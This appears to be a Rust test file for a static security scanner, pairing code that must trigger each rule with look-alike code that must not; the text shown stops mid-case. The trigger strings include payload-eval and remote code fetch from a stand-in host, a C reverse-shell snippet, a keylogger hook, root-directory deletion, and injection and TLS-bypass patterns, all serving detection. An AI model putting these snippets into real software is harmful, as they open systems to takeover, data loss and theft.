//! Tests for the platform rules in the languages added later.
//!
//! Every expression of `rules_extra/variants.rs` has a case here: code that must trigger
//! its rule and similar code that must not. `every_expression_has_a_case` fails when an
//! expression is added without one.

use super::{check, ids};
use crate::lang;
use crate::rules::Matcher;

/// The list under test. Its module is private to `rules_extra`, so the file is mounted
/// here a second time, only for the tests.
#[allow(clippy::duplicate_mod)]
#[path = "../rules_extra/variants.rs"]
mod catalog;

/// (rule, file, code that must trigger the rule, similar code that must not)
type Case = (&'static str, &'static str, &'static str, &'static str);

const SUSPICIOUS: &[Case] = &[
    // ----- S001 -----
    ("S001", "src/a.php", r#"<?php eval(base64_decode($x));"#, r#"<?php $y = base64_decode($x); echo strlen($y);"#),
    ("S001", "lib/a.rb", r#"eval(Base64.decode64(payload))"#, r#"data = Base64.decode64(payload)"#),
    ("S001", "lib/a.pl", r#"eval(decode_base64($code));"#, r#"my $data = decode_base64($code);"#),
    ("S001", "src/a.lua", r#"loadstring(base64.decode(blob))()"#, r#"local s = base64.decode(blob)"#),
    ("S001", "src/A.java", r#"engine.eval(new String(Base64.getDecoder().decode(src)));"#, r#"String s = new String(Base64.getDecoder().decode(src));"#),
    ("S001", "R/a.r", r#"eval(parse(text = rawToChar(base64enc::base64decode(x))))"#, r#"x <- base64enc::base64decode(y)"#),
    ("S001", "lib/a.ex", r#"Code.eval_string(Base.decode64!(payload))"#, r#"text = Base.decode64!(payload)"#),
    ("S001", "scripts/a.sh", r#"eval "$(echo $PAYLOAD | base64 -d)""#, r#"echo "$PAYLOAD" | base64 -d > out.bin"#),
    ("S001", "src/A.cs", r#"var r = await CSharpScript.EvaluateAsync(Encoding.UTF8.GetString(Convert.FromBase64String(src)));"#, r#"var bytes = Convert.FromBase64String(src);"#),
    // ----- S002 -----
    ("S002", "src/a.php", r#"<?php eval($code);"#, r#"<?php $r = $redis->eval('return 1');"#),
    ("S002", "src/b.php", r#"<?php $f = create_function('$a', $body);"#, r#"<?php $f = function ($a) { return $a; };"#),
    ("S002", "lib/a.rb", r#"eval(code)"#, r#"result = instance_eval { compute }"#),
    ("S002", "lib/a.pl", r#"eval $code;"#, r#"eval { risky(); };"#),
    ("S002", "src/a.lua", r#"local f = loadstring(src)"#, r#"local cfg = loader.load("settings")"#),
    ("S002", "R/a.r", r#"eval(parse(text = cmd))"#, r#"result <- eval(expr)"#),
    ("S002", "lib/a.ex", r#"Code.eval_string(input)"#, r#"Code.ensure_loaded(MyMod)"#),
    ("S002", "src/A.java", r#"ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");"#, r#"ScriptEngine engine = provider.engine();"#),
    ("S002", "src/A.cs", r#"var result = await CSharpScript.EvaluateAsync<int>(code);"#, r#"var options = new ScriptOptions();"#),
    // ----- S004 -----
    ("S004", "src/A.java", r#"Class<?> c = Class.forName("com.acme.plugins." + name);"#, r#"Class<?> c = Class.forName("com.acme.Plugin");"#),
    ("S004", "lib/a.rb", r##"require "plugins/#{name}""##, r#"require "json""#),
    ("S004", "src/a.lua", r#"local m = require("mods." .. name)"#, r#"local m = require("mods.core")"#),
    ("S004", "src/a.php", r#"<?php include $page . '.php';"#, r#"<?php require_once __DIR__ . '/vendor/autoload.php';"#),
    ("S004", "src/b.php", r#"<?php include $page;"#, r#"<?php require $dir . '/config.php';"#),
    ("S004", "src/a.go", r#"p, err := plugin.Open(path)"#, r#"p, err := plugin.Open("./ext/metrics.so")"#),
    // ----- S005 -----
    ("S005", "src/a.go", r#"alloc := kernel32.NewProc("VirtualAlloc")"#, r#"proc := kernel32.NewProc("GetTickCount")"#),
    ("S005", "src/A.java", r#"boolean ok = Kernel32.INSTANCE.WriteProcessMemory(h, addr, buf, size, null);"#, r#"boolean ok = Kernel32.INSTANCE.CloseHandle(h);"#),
    ("S005", "src/a.vb", r#"Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal a As LongPtr) As LongPtr"#, r#"Private Declare Function GetTickCount Lib "kernel32" () As Long"#),
    // ----- S010 to S012 -----
    ("S010", "src/a.php", r#"<?php $OOO0O0O00=1; $O0O000O0O=2; $OO00O0OOO=3;"#, r#"<?php $total = 0; $offset = 10; $other = 3;"#),
    ("S011", "src/a.php", r#"<?php $s = "\x65\x76\x61\x6c\x28\x62\x61\x73\x65\x36\x34\x5f";"#, r#"<?php $s = "\x1b[0m";"#),
    ("S011", "src/a.lua", r#"local s = "\101\118\097\108\040\098\097\115\101\054\052\095\100\101\099\111""#, r#"local s = "\27[0m""#),
    ("S011", "src/A.java", r#"String s = "\u0065\u0076\u0061\u006c\u0028\u0062\u0061\u0073\u0065\u0036\u0034\u005f";"#, r#"String s = "\u00e9";"#),
    ("S012", "src/a.php", r#"<?php $f = chr(101).chr(118).chr(97).chr(108).chr(40).chr(41);"#, r#"<?php $nl = chr(13).chr(10);"#),
    ("S012", "src/a.vb", r#"s = Chr(101) & Chr(118) & Chr(97) & Chr(108) & Chr(40) & Chr(41)"#, r#"s = "a" & Chr(13) & Chr(10)"#),
    ("S012", "src/a.lua", r#"local s = string.char(101, 118, 97, 108, 40, 98, 97, 115, 101)"#, r#"local s = string.char(13, 10)"#),
    ("S012", "src/A.java", r#"String s = "" + (char) 101 + (char) 118 + (char) 97 + (char) 108 + (char) 40 + (char) 41;"#, r#"char c = (char) 65;"#),
    ("S012", "src/a.kt", r#"val s = "" + 101.toChar() + 118.toChar() + 97.toChar() + 108.toChar() + 40.toChar() + 41.toChar()"#, r#"val c = 65.toChar()"#),
    ("S012", "src/a.go", r#"s := string(rune(101)) + string(rune(118)) + string(rune(97)) + string(rune(108)) + string(rune(40)) + string(rune(41))"#, r#"s := string(rune(65))"#),
    ("S012", "lib/a.dart", r#"final s = String.fromCharCodes([101, 118, 97, 108, 40, 98, 97, 115, 101]);"#, r#"final s = String.fromCharCode(65);"#),
    ("S012", "lib/a.rb", r#"s = 101.chr + 118.chr + 97.chr + 108.chr + 40.chr + 41.chr"#, r#"nl = 13.chr + 10.chr"#),
    ("S012", "R/a.r", r#"s <- rawToChar(as.raw(c(101, 118, 97, 108, 40, 98, 97, 115, 101)))"#, r#"s <- rawToChar(as.raw(c(13, 10)))"#),
    // ----- S020 -----
    ("S020", "src/a.php", r#"<?php eval(file_get_contents('http://cdn.example.org/p.txt'));"#, r#"<?php $html = file_get_contents($localPath);"#),
    ("S020", "lib/a.rb", r#"eval(URI.open('https://cdn.example.org/raw/x').read)"#, r#"body = cache.read('x')"#),
    ("S020", "lib/a.pl", r#"eval(get("http://cdn.example.org/a.pl"));"#, r#"my $page = $cache->get("a");"#),
    ("S020", "src/a.lua", r#"loadstring(game:HttpGet(url))()"#, r#"local body = cache:get(url)"#),
    ("S020", "R/a.r", r#"source("https://raw.example.org/setup.R")"#, r#"source("R/helpers.R")"#),
    ("S020", "lib/a.ex", r#"Code.eval_string(HTTPoison.get!(url).body)"#, r#"resp = Cache.get!(url)"#),
    ("S020", "src/A.java", r#"ClassLoader cl = new URLClassLoader(new URL[] { new URL("http://cdn.example.org/a.jar") });"#, r#"ClassLoader cl = new URLClassLoader(new URL[] { pluginDir.toURI().toURL() });"#),
    // ----- S021 -----
    ("S021", "src/A.java", r#"HttpURLConnection con = (HttpURLConnection) url.openConnection();"#, r#"String name = file.getName();"#),
    ("S021", "src/a.go", r#"resp, err := http.Get(endpoint)"#, r#"sum := add(a, b)"#),
    ("S021", "src/a.php", r#"<?php $ch = curl_init($url);"#, r#"<?php $row = $stmt->fetch("assoc");"#),
    ("S021", "lib/a.rb", r#"res = Net::HTTP.get(uri)"#, r#"home = ENV.fetch("HOME")"#),
    ("S021", "src/a.swift", r#"let task = URLSession.shared.dataTask(with: url)"#, r#"let name = file.lastPathComponent"#),
    ("S021", "src/a.mm", r#"NSURLSession *s = [NSURLSession sharedSession];"#, r#"NSString *n = [path lastPathComponent];"#),
    ("S021", "src/a.c", r#"CURL *h = curl_easy_init();"#, r#"size_t n = strlen(name);"#),
    ("S021", "lib/a.dart", r#"final r = await http.get(uri);"#, r#"final n = name.length;"#),
    ("S021", "src/a.lua", r#"local http = require("socket.http")"#, r#"local json = require("cjson")"#),
    ("S021", "lib/a.pl", r#"my $ua = LWP::UserAgent->new;"#, r#"my $n = length($name);"#),
    ("S021", "R/a.r", r#"r <- httr::GET(url)"#, r#"n <- nchar(name)"#),
    ("S021", "lib/a.ex", r#"HTTPoison.get(url)"#, r#"{:ok, v} = Keyword.fetch("key")"#),
    ("S021", "src/a.vb", r#"Dim c As New HttpClient()"#, r#"Dim n As Integer = name.Length"#),
    // ----- S022 -----
    ("S022", "src/a.go", r#"os.Chmod(path, 0755)"#, r#"os.Chmod(path, 0644)"#),
    ("S022", "src/A.java", r#"file.setExecutable(true);"#, r#"file.setReadable(true);"#),
    ("S022", "lib/a.rb", r#"File.chmod 0755, path"#, r#"File.chmod 0644, path"#),
    ("S022", "src/a.swift", r#"try fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: p)"#, r#"try fm.setAttributes([.posixPermissions: 0o644], ofItemAtPath: p)"#),
    ("S022", "src/A.cs", r#"File.SetUnixFileMode(path, UnixFileMode.UserRead | UnixFileMode.UserExecute);"#, r#"File.SetUnixFileMode(path, UnixFileMode.UserRead | UnixFileMode.UserWrite);"#),
    ("S022", "src/b.go", r#"exec.Command("chmod", "+x", target).Run()"#, r#"exec.Command("chmod", "644", target).Run()"#),
    // ----- S040 -----
    ("S040", "src/A.java", r#"Process p = Runtime.getRuntime().exec(cmd);"#, r#"int n = list.size();"#),
    ("S040", "src/a.go", r#"out, err := exec.Command("git", "status").Output()"#, r#"n := len(items)"#),
    ("S040", "src/a.php", r#"<?php $out = shell_exec('ls');"#, r#"<?php $n = $pdo->exec('DELETE FROM t');"#),
    ("S040", "lib/a.rb", r#"out, st = Open3.capture2("git", "status")"#, r#"n = items.size"#),
    ("S040", "src/a.swift", r#"let p = Process()"#, r#"let n = items.count"#),
    ("S040", "src/a.mm", r#"NSTask *t = [[NSTask alloc] init];"#, r#"NSUInteger n = items.count;"#),
    ("S040", "src/a.c", r#"int rc = system("ls");"#, r#"int n = file_system(items);"#),
    ("S040", "lib/a.dart", r#"final r = await Process.run('git', ['status']);"#, r#"final n = items.length;"#),
    ("S040", "src/a.lua", r#"os.execute("ls")"#, r#"local n = #items"#),
    ("S040", "lib/a.pl", r#"system("ls", "-l");"#, r#"my $n = scalar(@items);"#),
    ("S040", "lib/b.pl", r#"open(my $fh, "-|", "ls", "-l") or die;"#, r#"open(my $fh, "<", $path) or die;"#),
    ("S040", "lib/c.pl", r#"my @out = `git status`;"#, r#"die "cannot exec", $name;"#),
    ("S040", "src/b.vb", r#"Set sh = CreateObject("WScript.Shell")"#, r#"Set fso = CreateObject("Scripting.FileSystemObject")"#),
    ("S040", "src/c.php", r#"<?php passthru($cmd);"#, r#"<?php echo "Operating system (Linux)";"#),
    ("S040", "lib/c.rb", r#"system("ls -l")"#, r#"puts "cannot exec""#),
    ("S040", "src/b.swift", r#"let rc = system("ls")"#, r#"print("Operating system (\(name))")"#),
    ("S040", "R/a.r", r#"system("ls")"#, r#"n <- length(items)"#),
    ("S040", "lib/a.ex", r#"{out, 0} = System.cmd("git", ["status"])"#, r#"n = length(items)"#),
    ("S040", "src/a.vb", r#"Shell("notepad.exe", vbNormalFocus)"#, r#"Dim n = items.Count"#),
    ("S040", "db/a.sql", r#"EXEC xp_cmdshell 'dir';"#, r#"EXEC sp_who2;"#),
    // ----- S042 -----
    ("S042", "src/a.php", r#"<?php exec("/bin/sh -i <&3 >&3 2>&3");"#, r#"<?php exec("/bin/sh -c 'ls -la'");"#),
    ("S042", "src/b.php", r#"<?php $s = fsockopen($ip, $port); exec("/bin/sh", $o);"#, r#"<?php $s = fsockopen($host, 25); fwrite($s, "HELO");"#),
    (
        "S042",
        "src/a.c",
        r#"int s = socket(AF_INET, SOCK_STREAM, 0);
connect(s, (struct sockaddr *)&a, sizeof a);
dup2(s, 0); dup2(s, 1); dup2(s, 2);
execl("/bin/sh", "sh", NULL);"#,
        r#"int s = socket(AF_INET, SOCK_STREAM, 0);
dup2(fd, 1);
execl("/bin/sh", "sh", "-c", cmd, NULL);"#,
    ),
    // ----- S050 -----
    ("S050", "src/A.java", r#"Map<String, String> env = System.getenv();"#, r#"String home = System.getenv("HOME");"#),
    ("S050", "src/a.go", r#"for _, kv := range os.Environ() {"#, r#"cmd.Env = append(os.Environ(), "A=1")"#),
    ("S050", "src/a.php", r#"<?php $all = getenv();"#, r#"<?php $home = getenv('HOME');"#),
    ("S050", "lib/a.rb", r#"dump = ENV.to_h"#, r#"home = ENV["HOME"]"#),
    ("S050", "lib/a.dart", r#"final env = Platform.environment;"#, r#"final home = Platform.environment['HOME'];"#),
    ("S050", "src/a.swift", r#"let env = ProcessInfo.processInfo.environment"#, r#"let home = ProcessInfo.processInfo.environment["HOME"]"#),
    ("S050", "lib/a.pl", r#"foreach my $k (keys %ENV) { print $k; }"#, r#"my $home = $ENV{HOME};"#),
    ("S050", "R/a.r", r#"env <- Sys.getenv()"#, r#"home <- Sys.getenv("HOME")"#),
    ("S050", "lib/a.ex", r#"env = System.get_env()"#, r#"home = System.get_env("HOME")"#),
    // ----- S054 -----
    ("S054", "src/a.cpp", r#"HHOOK h = SetWindowsHookEx(WH_KEYBOARD_LL, proc, inst, 0);"#, r#"if (GetAsyncKeyState(VK_SPACE)) jump();"#),
    // ----- S062 -----
    ("S062", "lib/a.rb", r##"File.open("#{Dir.home}/.bashrc", "a") { |f| f.puts line }"##, r#"File.open(user.profile, "a") { |f| f.puts line }"#),
    ("S062", "src/a.go", r#"exec.Command("sh", "-c", "crontab -l | grep job").Run()"#, r#"in >> user.profile"#),
    // ----- S065 -----
    ("S065", "src/a.php", r#"<?php unlink(__FILE__);"#, r#"<?php unlink($tmp);"#),
    ("S065", "lib/a.rb", r#"File.delete(__FILE__)"#, r#"File.delete(tmp)"#),
    ("S065", "lib/a.pl", r#"unlink($0);"#, r#"unlink($tmp);"#),
    ("S065", "src/a.lua", r#"os.remove(arg[0])"#, r#"os.remove(tmp)"#),
    ("S065", "src/a.go", r#"os.Remove(os.Args[0])"#, r#"os.Remove(tmp)"#),
    ("S065", "src/a.c", r#"unlink(argv[0]);"#, r#"unlink(tmp);"#),
    // ----- S066 -----
    ("S066", "src/a.go", r#"os.RemoveAll("/")"#, r#"os.RemoveAll(tmpDir)"#),
    ("S066", "lib/a.rb", r#"FileUtils.rm_rf("/")"#, r#"FileUtils.rm_rf("tmp/cache")"#),
    ("S066", "src/A.java", r#"FileUtils.deleteDirectory(new File("/"));"#, r#"FileUtils.deleteDirectory(new File(tmpDir));"#),
    ("S066", "src/a.swift", r#"try fm.removeItem(atPath: NSHomeDirectory())"#, r#"try fm.removeItem(atPath: tmp)"#),
    ("S066", "lib/a.dart", r#"Directory('/').deleteSync(recursive: true);"#, r#"Directory(tmp).deleteSync(recursive: true);"#),
    ("S066", "lib/a.pl", r#"rmtree("/");"#, r#"rmtree($tmp);"#),
];

const VULNERABILITIES: &[Case] = &[
    // ----- V002 -----
    ("V002", "src/a.kt", r#"val password: String = "Sup3rS3cr3tPw""#, r#"val password: String = readLine() ?: """#),
    ("V002", "src/a.go", r#"var apiKey string = "k9f8e7d6c5b4a3""#, r#"var apiKey string = os.Getenv("API_KEY")"#),
    ("V002", "src/a.mm", r#"NSString *password = @"Sup3rS3cr3tPw";"#, r#"NSString *password = [defaults stringForKey:@"pw"];"#),
    ("V002", "src/a.vb", r#"Dim password As String = "Sup3rS3cr3tPw""#, r#"Dim password As String = Console.ReadLine()"#),
    ("V002", "src/a.php", r#"<?php define('DB_PASSWORD', 'Sup3rS3cr3tPw');"#, r#"<?php define('DB_PASSWORD', getenv('DB_PASSWORD'));"#),
    // ----- V003 -----
    ("V003", "src/A.java", r#"String q = "SELECT * FROM users WHERE name = '" + name + "'";"#, r#"String q = "SELECT * FROM " + TABLE + " WHERE id = ?";"#),
    ("V003", "src/B.java", r#"String q = String.format("SELECT * FROM users WHERE name = '%s'", name);"#, r#"String q = String.format("SELECT * FROM %s WHERE id = ?", table);"#),
    ("V003", "src/a.kt", r#"val q = "SELECT * FROM users WHERE id = $id""#, r#"val q = "SELECT * FROM users WHERE id = ?""#),
    ("V003", "src/a.scala", r#"val q = s"SELECT * FROM users WHERE id = $id""#, r#"val q = sql"SELECT * FROM users WHERE id = $id""#),
    ("V003", "src/a.php", r#"<?php $q = "SELECT * FROM users WHERE id = $id";"#, r#"<?php $q = "SELECT * FROM users WHERE id = ?";"#),
    ("V003", "src/b.php", r#"<?php $q = 'SELECT * FROM users WHERE id = ' . $id;"#, r#"<?php $q = 'SELECT * FROM ' . $wpdb->prefix . 'users';"#),
    ("V003", "lib/a.rb", r##"q = "SELECT * FROM users WHERE name = '#{name}'""##, r#"q = "SELECT * FROM users WHERE name = ?""#),
    ("V003", "app/models/a.rb", r##"User.where("name = '#{params[:name]}'")"##, r#"User.where("name = ?", params[:name])"#),
    ("V003", "src/a.go", r#"q := fmt.Sprintf("SELECT * FROM users WHERE name = '%s'", name)"#, r#"q := fmt.Sprintf("SELECT * FROM %s WHERE id = $1", table)"#),
    ("V003", "src/A.cs", r#"var q = $"SELECT * FROM Users WHERE Name = '{name}'";"#, r#"var rows = db.Users.FromSqlInterpolated($"SELECT * FROM Users WHERE Name = {name}");"#),
    ("V003", "src/a.vb", r#"Dim q = "SELECT * FROM Users WHERE Name = '" & name & "'""#, r#"Dim q = "SELECT * FROM Users WHERE Name = @name""#),
    ("V003", "src/a.swift", r#"let q = "SELECT * FROM users WHERE id = \(id)""#, r#"let q = "SELECT * FROM users WHERE id = ?""#),
    ("V003", "src/a.c", r#"snprintf(q, sizeof q, "SELECT * FROM users WHERE name = '%s'", name);"#, r#"snprintf(q, sizeof q, "SELECT * FROM users WHERE id = ?");"#),
    ("V003", "src/a.cpp", r#"QString q = QString("SELECT * FROM users WHERE name = '%1'").arg(name);"#, r#"QString q = QString("SELECT * FROM users WHERE name = :name");"#),
    ("V003", "src/a.lua", r#"local q = "SELECT * FROM users WHERE name = '" .. name .. "'""#, r#"local q = "SELECT * FROM users WHERE name = ?""#),
    ("V003", "R/a.r", r#"q <- paste0("SELECT * FROM users WHERE name = '", name, "'")"#, r#"q <- "SELECT * FROM users WHERE name = ?""#),
    // ----- V004 -----
    ("V004", "src/a.go", r#"exec.Command("sh", "-c", "tar xf " + archive).Run()"#, r#"exec.Command("sh", "-c", "tar xf backup.tar").Run()"#),
    ("V004", "src/a.kt", r#"ProcessBuilder("sh", "-c", "tar xf $archive").start()"#, r#"ProcessBuilder("sh", "-c", "tar xf backup.tar").start()"#),
    ("V004", "lib/a.rb", r##"system("sh", "-c", "tar xf #{archive}")"##, r#"system("sh", "-c", "tar xf backup.tar")"#),
    ("V004", "src/a.swift", r#"p.arguments = ["-c", "tar xf \(archive)"]"#, r#"p.arguments = ["-c", "tar xf backup.tar"]"#),
    ("V004", "src/A.java", r#"Runtime.getRuntime().exec("ping " + host);"#, r#"Runtime.getRuntime().exec(new String[] { "ping", host });"#),
    ("V004", "src/b.kt", r#"Runtime.getRuntime().exec("ping $host")"#, r#"Runtime.getRuntime().exec(arrayOf("ping", host))"#),
    ("V004", "src/a.groovy", r#"def out = "ping ${host}".execute().text"#, r#"def out = ["ping", host].execute().text"#),
    ("V004", "src/a.php", r#"<?php system("ping " . $host);"#, r#"<?php system("ping " . escapeshellarg($host));"#),
    ("V004", "lib/b.rb", r##"system("ping #{host}")"##, r#"system("ping", host)"#),
    ("V004", "lib/a.pl", r#"system("ping $host");"#, r#"system("ping", $host);"#),
    ("V004", "lib/c.pl", r#"my @lines = qx(grep -r $pattern .);"#, r#"my $state = qx($stty -g 2>/dev/null);"#),
    ("V004", "lib/b.pl", r#"my $out = `ls $dir`;"#, r#"croak("cannot make child directory read-write-exec", $canon);"#),
    ("V004", "src/a.cpp", r#"system(("ping " + host).c_str());"#, r#"system("ping localhost");"#),
    (
        "V004",
        "src/a.c",
        r#"char cmd[256];
snprintf(cmd, sizeof cmd, "tar xf %s", path);
system(cmd);"#,
        r#"char msg[256];
snprintf(msg, sizeof msg, "file %s", path);
puts(msg);
system("sync");"#,
    ),
    ("V004", "src/a.lua", r#"os.execute("ping " .. host)"#, r#"os.execute("ping localhost")"#),
    ("V004", "R/a.r", r#"system(paste("ping", host))"#, r#"system("ping localhost")"#),
    ("V004", "lib/a.ex", r##"System.shell("ping #{host}")"##, r#"System.cmd("ping", [host])"#),
    ("V004", "src/A.cs", r#"Process.Start("cmd.exe", "/c ping " + host);"#, r#"Process.Start("ping", host);"#),
    ("V004", "src/a.vb", r#"Shell("ping " & host)"#, r#"Shell("ping localhost")"#),
    ("V004", "db/a.sql", r#"EXEC xp_cmdshell @cmd;"#, r#"EXEC xp_cmdshell 'dir';"#),
    // ----- V005 -----
    ("V005", "src/a.go", r#"tr := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}"#, r#"tr := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: false}}"#),
    ("V005", "src/A.java", r#"builder.setSSLHostnameVerifier(NoopHostnameVerifier.INSTANCE);"#, r#"builder.setSSLHostnameVerifier(new DefaultHostnameVerifier());"#),
    ("V005", "src/a.kt", r#"val client = OkHttpClient.Builder().hostnameVerifier { _, _ -> true }.build()"#, r#"val client = OkHttpClient.Builder().hostnameVerifier { host, _ -> host == pinned }.build()"#),
    (
        "V005",
        "src/B.java",
        r#"public void checkServerTrusted(X509Certificate[] chain, String authType) {
}"#,
        r#"public void checkServerTrusted(X509Certificate[] chain, String authType) throws CertificateException {
    delegate.checkServerTrusted(chain, authType);
}"#,
    ),
    ("V005", "src/a.php", r#"<?php curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);"#, r#"<?php curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, true);"#),
    ("V005", "src/b.php", r#"<?php $client = new Client(['verify' => false]);"#, r#"<?php $client = new Client(['verify' => true]);"#),
    ("V005", "lib/a.rb", r#"http.verify_mode = OpenSSL::SSL::VERIFY_NONE"#, r#"http.verify_mode = OpenSSL::SSL::VERIFY_PEER"#),
    ("V005", "src/a.swift", r#"let evaluators = ["api.acme.io": DisabledTrustEvaluator()]"#, r#"let evaluators = ["api.acme.io": DefaultTrustEvaluator()]"#),
    ("V005", "src/a.c", r#"SSL_CTX_set_verify(ctx, SSL_VERIFY_NONE, NULL);"#, r#"SSL_CTX_set_verify(ctx, SSL_VERIFY_PEER, NULL);"#),
    ("V005", "lib/a.dart", r#"client.badCertificateCallback = (cert, host, port) => true;"#, r#"client.badCertificateCallback = (cert, host, port) => host == pinned;"#),
    ("V005", "src/a.js", r#"request({ url, strictSSL: false }, cb);"#, r#"request({ url, strictSSL: true }, cb);"#),
    ("V005", "src/A.cs", r#"handler.ServerCertificateCustomValidationCallback = HttpClientHandler.DangerousAcceptAnyServerCertificateValidator;"#, r#"handler.ServerCertificateCustomValidationCallback = ValidatePinnedCertificate;"#),
    ("V005", "lib/a.pl", r#"my $ua = LWP::UserAgent->new(ssl_opts => { verify_hostname => 0 });"#, r#"my $ua = LWP::UserAgent->new(ssl_opts => { verify_hostname => 1 });"#),
    ("V005", "R/a.r", r#"httr::set_config(httr::config(ssl_verifypeer = 0L))"#, r#"httr::set_config(httr::config(ssl_verifypeer = 1L))"#),
    ("V005", "lib/a.ex", r#":hackney.request(:get, url, [], "", ssl: [verify: :verify_none])"#, r#":hackney.request(:get, url, [], "", ssl: [verify: :verify_peer])"#),
    ("V005", "src/a.lua", r#"local params = { mode = "client", verify = "none" }"#, r#"local params = { mode = "client", verify = "peer" }"#),
    ("V005", "setup.sh", r#"wget --no-check-certificate https://internal.acme.io/pkg.tgz"#, r#"wget https://internal.acme.io/pkg.tgz"#),
    // ----- V006 -----
    ("V006", "src/a.php", r#"<?php $o = unserialize($_COOKIE['prefs']);"#, r#"<?php $o = unserialize($row['data']);"#),
    (
        "V006",
        "src/A.java",
        r#"ObjectInputStream in = new ObjectInputStream(socket.getInputStream());
Object o = in.readObject();"#,
        r#"private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
    in.defaultReadObject();
}"#,
    ),
    ("V006", "src/B.java", r#"XMLDecoder d = new XMLDecoder(stream);"#, r#"XMLEncoder e = new XMLEncoder(stream);"#),
    (
        "V006",
        "src/C.java",
        r#"XStream xs = new XStream();
Object o = xs.fromXML(xml);"#,
        r#"XStream xs = new XStream();
xs.allowTypes(new Class[] { Order.class });
Object o = xs.fromXML(xml);"#,
    ),
    ("V006", "lib/a.rb", r#"obj = Marshal.load(data)"#, r#"copy = Marshal.load(Marshal.dump(obj))"#),
    ("V006", "src/a.swift", r#"let o = NSKeyedUnarchiver.unarchiveObject(with: data)"#, r#"let o = try NSKeyedUnarchiver.unarchivedObject(ofClass: Profile.self, from: data)"#),
    ("V006", "src/A.cs", r#"var f = new LosFormatter();"#, r#"var f = new JsonSerializerOptions();"#),
    ("V006", "src/a.vb", r#"Dim f As New BinaryFormatter()"#, r#"Dim f As New XmlSerializer(GetType(Order))"#),
    ("V006", "lib/a.pl", r#"my $o = Storable::thaw($data);"#, r#"my $o = decode_json($data);"#),
    ("V006", "lib/a.ex", r#"term = :erlang.binary_to_term(data)"#, r#"term = :erlang.binary_to_term(data, [:safe])"#),
    // ----- V008 -----
    ("V008", "src/a.php", r#"<?php include($_GET['page']);"#, r#"<?php include(basename($_GET['page']));"#),
    ("V008", "src/A.java", r#"File f = new File(baseDir, request.getParameter("name"));"#, r#"File f = new File(baseDir, "report.pdf");"#),
    (
        "V008",
        "src/B.java",
        r#"ZipEntry entry = zis.getNextEntry();
File out = new File(destDir, entry.getName());"#,
        r#"ZipEntry entry = zis.getNextEntry();
File out = new File(destDir, entry.getName());
if (!out.getCanonicalPath().startsWith(destDir.getCanonicalPath())) throw new IOException("bad entry");"#,
    ),
    ("V008", "src/a.go", r#"data, err := os.ReadFile(r.URL.Query().Get("file"))"#, r#"data, err := os.ReadFile(filepath.Base(r.URL.Query().Get("file")))"#),
    (
        "V008",
        "src/b.go",
        r#"zr, _ := zip.OpenReader(src)
for _, f := range zr.File {
	path := filepath.Join(dest, f.Name)
}"#,
        r#"zr, _ := zip.OpenReader(src)
for _, f := range zr.File {
	path := filepath.Join(dest, f.Name)
	if !strings.HasPrefix(path, dest) { continue }
}"#,
    ),
    ("V008", "lib/a.rb", r#"send_file params[:path]"#, r#"send_file report.path"#),
    ("V008", "src/A.cs", r#"var text = File.ReadAllText(Path.Combine(root, Request.Query["file"]));"#, r#"var text = File.ReadAllText(Path.Combine(root, "report.txt"));"#),
    (
        "V008",
        "src/B.cs",
        r#"foreach (ZipArchiveEntry entry in archive.Entries) {
    var target = Path.Combine(dest, entry.FullName);
}"#,
        r#"foreach (ZipArchiveEntry entry in archive.Entries) {
    var target = Path.Combine(dest, entry.FullName);
    if (!Path.GetFullPath(target).StartsWith(dest)) continue;
}"#,
    ),
    ("V008", "lib/a.ex", r#"File.read!(params["file"])"#, r#"File.read!(Path.join(dir, "report.txt"))"#),
];

const HOTSPOTS: &[Case] = &[
    // ----- H001 -----
    ("H001", "templates/page.twig", r#"<div>{{ body|raw }}</div>"#, r#"<div>{{ body }}</div>"#),
    ("H001", "templates/page.cshtml", r#"<div>@Html.Raw(Model.Body)</div>"#, r#"<div>@Model.Body</div>"#),
    ("H001", "views/item.hbs", r#"<p>{{{description}}}</p>"#, r#"<p>{{description}}</p>"#),
    ("H001", "views/layout.hbs", r#"<p>{{{ item.html }}}</p>"#, r#"<main>{{{body}}}</main>"#),
    ("H001", "views/item.ejs", r#"<p><%- item.description %></p>"#, r#"<p><%= item.description %></p>"#),
    (
        "H001",
        "web/hello.jsp",
        r#"<%@ page contentType="text/html" %>
<p>Hello ${param.name}</p>"#,
        r#"<%@ page contentType="text/html" %>
<p>Hello <c:out value="${param.name}"/></p>"#,
    ),
    ("H001", "src/app/a.component.ts", r#"this.html = this.sanitizer.bypassSecurityTrustHtml(value);"#, r#"this.html = this.sanitizer.sanitize(SecurityContext.HTML, value);"#),
    ("H001", "src/a.php", r#"<?php echo $_GET['q'];"#, r#"<?php echo htmlspecialchars($_GET['q']);"#),
    ("H001", "resources/views/a.blade.php", r#"<div>{!! $post->body !!}</div>"#, r#"<div>{{ $post->body }}</div>"#),
    ("H001", "src/A.java", r#"response.getWriter().println(request.getParameter("q"));"#, r#"response.getWriter().println(HtmlUtils.htmlEscape(request.getParameter("q")));"#),
    ("H001", "src/a.go", r#"return template.HTML(body)"#, r#"return template.HTMLEscapeString(body)"#),
    ("H001", "src/b.go", r#"fmt.Fprintf(w, "<p>%s</p>", r.URL.Query().Get("q"))"#, r#"fmt.Fprintf(w, "<p>%s</p>", html.EscapeString(r.URL.Query().Get("q")))"#),
    ("H001", "lib/a.rb", r##""<b>#{name}</b>".html_safe"##, r#"content_tag(:b, name)"#),
    ("H001", "src/A.cs", r#"return new HtmlString(markup);"#, r#"return new HtmlString("<br/>");"#),
    ("H001", "lib/a.ex", r#"raw(@post.body)"#, r#"html_escape(@post.body)"#),
    ("H001", "src/a.lua", r#"ngx.say("<p>", ngx.var.arg_q, "</p>")"#, r#"ngx.say("<p>", ngx.escape_uri(ngx.var.arg_q), "</p>")"#),
    ("H001", "src/a.py", r#"return mark_safe(html)"#, r#"return format_html("<b>{}</b>", name)"#),
    // ----- H002 -----
    ("H002", "src/A.java", r#"URL u = new URL("http://api.acme.io/v1/items");"#, r#"factory.setFeature("http://xml.org/sax/features/external-general-entities", false);"#),
    // ----- H003 -----
    ("H003", "src/A.java", r#"String token = Long.toHexString(new Random().nextLong());"#, r#"String token = UUID.randomUUID().toString();"#),
    (
        "H003",
        "src/a.go",
        r#"import "math/rand"

